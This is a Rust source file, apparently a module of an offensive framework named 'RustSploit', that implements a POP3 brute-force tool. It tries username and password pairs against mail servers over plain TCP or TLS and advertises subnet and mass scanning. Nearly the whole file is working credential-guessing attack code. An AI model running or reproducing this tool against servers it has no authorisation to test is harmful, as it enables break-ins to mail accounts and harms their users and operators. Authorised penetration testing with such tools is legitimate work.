//! POP3 credential probe — USER/PASS exchange over plain TCP or implicit
//! TLS. Harness concerns (wordlists, streaming, retries, loot) live in
//! `creds_helper` + the engine.

use anyhow::Result;
use native_tls::TlsConnector;
use std::io::{Read, Write};
use std::net::ToSocketAddrs;
use std::time::Duration;

use crate::module::{ModuleCtx, ModuleOutcome};
use crate::utils::LoginResult;
use crate::utils::cfg_prompt_yes_no;
use crate::utils::creds_helper::{self, CredsRun};

const DEFAULT_POP3_PORT: u16 = 110;
const DEFAULT_POP3S_PORT: u16 = 995;

pub(crate) fn info() -> crate::module_info::ModuleInfo {
    crate::module_info::ModuleInfo {
        name: "POP3 Brute Force".to_string(),
        description: "Brute-force POP3 authentication with SSL/TLS support. Tests credentials against POP3 mail servers with combo mode, retry logic, and subnet/mass scanning.".to_string(),
        authors: vec!["RustSploit Contributors".to_string()],
        references: vec![],
        disclosure_date: None,
        rank: crate::module_info::ModuleRank::Normal,
        default_port: Some(110),
    }
}

/// One failed probe attempt: wire message plus whether the engine should
/// retry it (transient transport faults) or record it as-is (deterministic
/// local rejections). Replaces the old classify-by-substring error enum.
struct ProbeFailure {
    message: String,
    retryable: bool,
}

fn fail(message: impl Into<String>, retryable: bool) -> ProbeFailure {
    ProbeFailure {
        message: message.into(),
        retryable,
    }
}

impl From<std::io::Error> for ProbeFailure {
    fn from(e: std::io::Error) -> Self {
        // Socket IO failures (timeout, refused, reset, broken pipe) are the
        // transient class the engine retries; the message keeps the cause.
        fail(format!("{e}"), true)
    }
}

pub(crate) async fn run(ctx: &ModuleCtx) -> Result<ModuleOutcome> {
    let use_ssl = cfg_prompt_yes_no("use_ssl", "Use SSL/TLS (POP3S)?", false).await?;
    let default_port = if use_ssl {
        DEFAULT_POP3S_PORT
    } else {
        DEFAULT_POP3_PORT
    };

    if ctx.is_cancelled() {
        return Ok(ModuleOutcome::ok());
    }
    let cancel = ctx.cancel.clone();
    let prompt_only = ctx.prompt_only;

    creds_helper::run(
        ctx,
        CredsRun {
            service_name: "pop3",
            default_port,
            source_module: "creds/generic/pop3_bruteforce",
            // No built-in defaults: wordlists are required.
            defaults: &[],
            password_only: false,
            skip_precheck: false,
        },
        move |host, port, user, pass, timeout| {
            let cancel = cancel.clone();
            async move {
                if prompt_only {
                    return LoginResult::Error {
                        message: "prompt-only dry run".to_string(),
                        retryable: false,
                    };
                }
                if cancel.is_cancelled() {
                    return LoginResult::Error {
                        message: "cancelled".to_string(),
                        retryable: false,
                    };
                }
                // Blocking std IO probe, kept off the async runtime; the
                // helper's outer timeout bounds the attempt.
                let joined = tokio::task::spawn_blocking(move || {
                    attempt_pop3_login(&host, port, &user, &pass, use_ssl, timeout, &cancel)
                })
                .await;
                match joined {
                    Ok(Ok(true)) => LoginResult::Success,
                    Ok(Ok(false)) => LoginResult::AuthFailed,
                    Ok(Err(f)) => LoginResult::Error {
                        message: f.message,
                        retryable: f.retryable,
                    },
                    Err(e) => LoginResult::Error {
                        message: format!("task panic: {e}"),
                        retryable: false,
                    },
                }
            }
        },
    )
    .await
}

/// Read one POP3 status line. A peer close (n == 0) must never be misreported
/// as an auth failure. Reads until a complete LF-terminated line arrives,
/// capped so a hostile server cannot stream unbounded data, and classifies
/// an early close as a connection error instead of a clean negative.
const MAX_POP3_LINE: usize = 4096;

fn read_pop3_line(
    stream: &mut impl Read,
    cancel: &tokio_util::sync::CancellationToken,
) -> std::result::Result<String, ProbeFailure> {
    let mut data: Vec<u8> = Vec::with_capacity(128);
    let mut chunk = [0u8; 512];
    loop {
        if cancel.is_cancelled() {
            return Err(fail("cancelled", false));
        }
        let n = stream.read(&mut chunk)?;
        if n == 0 {
            if data.is_empty() {
                // Peer closed without sending a status line: a connection
                // failure, never an authentication rejection.
                return Err(fail("connection closed before POP3 status line", true));
            }
            // EOF after partial data — use what the server sent.
            break;
        }
        let slice: &[u8] = match chunk.get(..n) {
            Some(s) => s,
            None => return Err(fail("POP3 short read slice", true)),
        };
        data.extend_from_slice(slice);
        if data.contains(&b'\n') {
            break;
        }
        if data.len() > MAX_POP3_LINE {
            return Err(fail(
                format!("POP3 response exceeded {MAX_POP3_LINE} bytes"),
                true,
            ));
        }
    }
    let text = String::from_utf8_lossy(&data);
    // Status line = up to the first CRLF/LF.
    match text.lines().next() {
        Some(line) => Ok(line.trim_end().to_string()),
        None => Err(fail("POP3 response contained no status line", true)),
    }
}

/// POP3 login exchange shared by SSL and plain connections:
/// Ok(true) = authenticated, Ok(false) = auth rejected, Err = classified.
fn pop3_authenticate(
    stream: &mut (impl Read + Write),
    user: &str,
    pass: &str,
    cancel: &tokio_util::sync::CancellationToken,
) -> std::result::Result<bool, ProbeFailure> {
    // CRLF injection guard: USER/PASS are interpolated into protocol lines,
    // so a credential containing CR/LF would inject extra POP3 commands.
    // Deterministic and local — never worth a retry.
    if user.contains(['\r', '\n']) || pass.contains(['\r', '\n']) {
        return Err(fail(
            "credential contains CR/LF — rejected (protocol injection guard)",
            false,
        ));
    }
    // Read the server greeting. A greeting that is not `+OK ...` (e.g. `-ERR`
    // or garbage) means the endpoint is not speaking POP3 correctly — that is
    // a connection/protocol problem, not a credential rejection.
    let greeting = read_pop3_line(stream, cancel)?;
    if !greeting.starts_with("+OK") {
        let safe_greeting = crate::utils::sanitize::scrub_stored_text(&greeting);
        return Err(fail(
            format!("unexpected POP3 server greeting: {safe_greeting}"),
            true,
        ));
    }

    // Send USER
    stream
        .write_all(format!("USER {user}\r\n").as_bytes())
        .map_err(ProbeFailure::from)?;
    let user_reply = read_pop3_line(stream, cancel)?;
    if user_reply.starts_with("-ERR") {
        // Server definitively rejected the username.
        return Ok(false);
    }
    if !user_reply.starts_with("+OK") {
        let safe_reply = crate::utils::sanitize::scrub_stored_text(&user_reply);
        return Err(fail(
            format!("unexpected reply to USER: {safe_reply}"),
            true,
        ));
    }

    // Send PASS
    stream
        .write_all(format!("PASS {pass}\r\n").as_bytes())
        .map_err(ProbeFailure::from)?;
    let pass_reply = read_pop3_line(stream, cancel)?;
    if pass_reply.starts_with("+OK") {
        if let Err(e) = stream.write_all(b"QUIT\r\n") {
            crate::meprintln!("[!] POP3 QUIT write error: {}", e);
        }
        if let Err(e) = stream.flush() {
            crate::meprintln!("[!] Flush error: {}", e);
        }
        return Ok(true);
    }
    if pass_reply.starts_with("-ERR") {
        // Server definitively rejected the credentials.
        return Ok(false);
    }

    let safe_reply = crate::utils::sanitize::scrub_stored_text(&pass_reply);
    Err(fail(
        format!("unexpected reply to PASS: {safe_reply}"),
        true,
    ))
}

fn attempt_pop3_login(
    target: &str,
    port: u16,
    user: &str,
    pass: &str,
    use_ssl: bool,
    timeout: Duration,
    cancel: &tokio_util::sync::CancellationToken,
) -> std::result::Result<bool, ProbeFailure> {
    let addr = crate::utils::network::format_host_port(target, port);

    let socket_addr = addr
        .to_socket_addrs()
        .map_err(ProbeFailure::from)?
        .next()
        .ok_or_else(|| fail("Resolution failed", true))?;
    let stream =
        crate::utils::blocking_tcp_connect(&socket_addr, timeout).map_err(ProbeFailure::from)?;
    if let Err(e) = stream.set_nodelay(true) {
        crate::meprintln!("[!] Socket option error: {}", e);
    }
    stream
        .set_read_timeout(Some(timeout))
        .map_err(ProbeFailure::from)?;
    stream
        .set_write_timeout(Some(timeout))
        .map_err(ProbeFailure::from)?;

    if use_ssl {
        let connector = TlsConnector::builder()
            .danger_accept_invalid_certs(!crate::utils::network::get_global_strict_tls())
            .build()
            .map_err(|e| fail(format!("TLS connector: {e}"), false))?;
        let mut tls_stream = connector
            .connect(target, stream)
            .map_err(|e| fail(format!("TLS handshake: {e}"), false))?;
        pop3_authenticate(&mut tls_stream, user, pass, cancel)
    } else {
        let mut plain_stream = stream;
        pop3_authenticate(&mut plain_stream, user, pass, cancel)
    }
}

/// Pre-flight validation: wordlist/credential-file paths and port values
/// that are already resolved (globals / API custom_prompts) are checked once,
/// so a bad option fails the run here instead of once per host.
async fn pop3_bruteforce_pre_check(ctx: &crate::module::ModuleCtx) -> anyhow::Result<()> {
    crate::utils::precheck::validate_common(ctx).await
}

crate::register_native_module!(
    crate::module::Category::Creds,
    "generic/pop3_bruteforce",
    native,
    pre_check = pop3_bruteforce_pre_check
);
